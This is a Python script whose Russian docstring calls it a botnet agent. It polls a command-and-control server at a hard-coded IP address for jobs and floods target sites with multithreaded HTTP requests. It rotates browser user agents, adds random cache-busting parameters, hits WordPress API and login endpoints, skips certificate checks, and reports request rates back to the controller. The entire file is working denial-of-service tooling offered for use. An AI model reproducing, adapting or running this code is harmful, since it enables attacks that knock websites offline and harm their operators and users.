"""Агент ботнета: stdlib-only, poll с центра, гонит HTTP-поток, шлёт статистику."""
from __future__ import annotations

import json
import os
import random
import socket
import ssl
import threading
import time
import urllib.parse
import urllib.request

CENTRAL = os.environ.get("CENTRAL_URL", "http://62.113.115.53").rstrip("/")
TOKEN = os.environ.get("BOTNET_TOKEN", "bn-secret-2026")
NODE = os.environ.get("NODE_NAME", socket.gethostname())
UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S921B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1",
]
_ssl_ctx = ssl.create_default_context()
_ssl_ctx.check_hostname = False
_ssl_ctx.verify_mode = ssl.CERT_NONE


def _tok(n=10):
    return "".join(random.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(n))


def parse_target(url):
    if "://" not in url:
        url = "http://" + url
    u = urllib.parse.urlsplit(url)
    scheme = (u.scheme or "http").lower()
    host = u.hostname or ""
    port = u.port or (443 if scheme == "https" else 80)
    path = u.path or "/"
    if u.query:
        path += "?" + u.query
    return scheme, host, port, path


def build_path(path, mode):
    sep = "&" if "?" in path else "?"
    r = _tok()
    if mode == "wp":
        return "/wp-json/wp/v2/pages?per_page=100&_fields=id&_r=" + r
    if mode == "amp":
        return "/wp-json/wp/v2/pages?per_page=100&_r=" + r
    if mode == "search":
        return path + sep + "s=" + r + "&r=" + r
    if mode == "login":
        return "/wp-login.php?r=" + r
    return path + sep + "_=" + r


def http_loop(job, stop, stats):
    scheme, host, port, path = parse_target(job["url"])
    mode = job.get("mode") or "get"
    conns = int(job.get("conns") or 50)
    use_ssl = scheme == "https"

    def one():
        while not stop.is_set():
            sock = None
            try:
                raw = socket.create_connection((host, port), timeout=5)
                raw.settimeout(6)
                if use_ssl:
                    sock = _ssl_ctx.wrap_socket(raw, server_hostname=host)
                else:
                    sock = raw
                while not stop.is_set():
                    p = build_path(path, mode)
                    ua = random.choice(UA_LIST)
                    close = (mode == "tcp")
                    conn_h = "close" if close else "keep-alive"
                    req = (
                        f"GET {p} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\n"
                        "Accept: */*\r\nAccept-Language: ru-RU,ru;q=0.9\r\n"
                        f"Connection: {conn_h}\r\n\r\n"
                    ).encode()
                    sock.sendall(req)
                    buf = b""
                    while b"\r\n\r\n" not in buf:
                        chunk = sock.recv(8192)
                        if not chunk:
                            raise ConnectionError("closed")
                        buf += chunk
                    head, rest = buf.split(b"\r\n\r\n", 1)
                    clen = 0
                    for line in head.split(b"\r\n"):
                        if line.lower().startswith(b"content-length:"):
                            try:
                                clen = int(line.split(b":", 1)[1].strip())
                            except Exception:
                                clen = 0
                    while len(rest) < clen and clen > 0:
                        chunk = sock.recv(16384)
                        if not chunk:
                            break
                        rest += chunk
                    stats["req"] += 1
                    stats["bytes"] += len(head) + len(rest)
                    if close:
                        break
            except Exception:
                stats["err"] += 1
            finally:
                if sock is not None:
                    try:
                        sock.close()
                    except Exception:
                        pass
                if not stop.is_set() and mode == "tcp":
                    time.sleep(0.01)

    threads = [threading.Thread(target=one, daemon=True) for _ in range(max(1, conns))]
    for t in threads:
        t.start()
    while not stop.is_set():
        time.sleep(0.2)
    stop.set()
    for t in threads:
        t.join(timeout=3)


def post(path, payload):
    data = json.dumps(payload).encode()
    req = urllib.request.Request(
        f"{CENTRAL}{path}?node={urllib.parse.quote(NODE)}&token={urllib.parse.quote(TOKEN)}",
        data=data, headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return json.loads(r.read().decode())
    except Exception:
        return None


def poll():
    url = f"{CENTRAL}/api/worker/poll?node={urllib.parse.quote(NODE)}&token={urllib.parse.quote(TOKEN)}"
    try:
        with urllib.request.urlopen(url, timeout=8) as r:
            return json.loads(r.read().decode())
    except Exception:
        return None


def heartbeat():
    post("/api/worker/stats", {"job_id": "", "node": NODE, "total": 0, "errors": 0,
                               "bytes": 0, "rps": 0, "bytes_rate": 0, "elapsed": 0,
                               "idle": True, "_ts": time.time()})


def main():
    while True:
        try:
            job = poll()
        except Exception:
            job = None
        if job and job.get("action") == "start" and job.get("job_id"):
            stop = threading.Event()
            stats = {"req": 0, "err": 0, "bytes": 0}
            t0 = time.time()
            th = threading.Thread(target=http_loop, args=(job, stop, stats), daemon=True)
            th.start()
            last_t = time.time(); last_req = 0; last_bytes = 0
            while not stop.is_set():
                time.sleep(1.0)
                now = time.time()
                post("/api/worker/stats", {
                    "job_id": job["job_id"], "node": NODE,
                    "total": stats["req"], "errors": stats["err"], "bytes": stats["bytes"],
                    "rps": (stats["req"] - last_req) / max(0.001, now - last_t),
                    "bytes_rate": (stats["bytes"] - last_bytes) / max(0.001, now - last_t),
                    "elapsed": int(now - t0),
                })
                last_t, last_req, last_bytes = now, stats["req"], stats["bytes"]
                st = post("/api/worker/poll", {})
                if not st or st.get("action") == "stop" or str(st.get("job_id") or "") != str(job["job_id"]):
                    stop.set()
                    break
            stop.set()
            th.join(timeout=5)
            post("/api/worker/stats", {
                "job_id": job["job_id"], "node": NODE,
                "total": stats["req"], "errors": stats["err"], "bytes": stats["bytes"],
                "rps": 0, "bytes_rate": 0, "elapsed": int(time.time() - t0), "done": True,
            })
            continue
        try:
            heartbeat()
        except Exception:
            pass
        time.sleep(2)


if __name__ == "__main__":
    main()
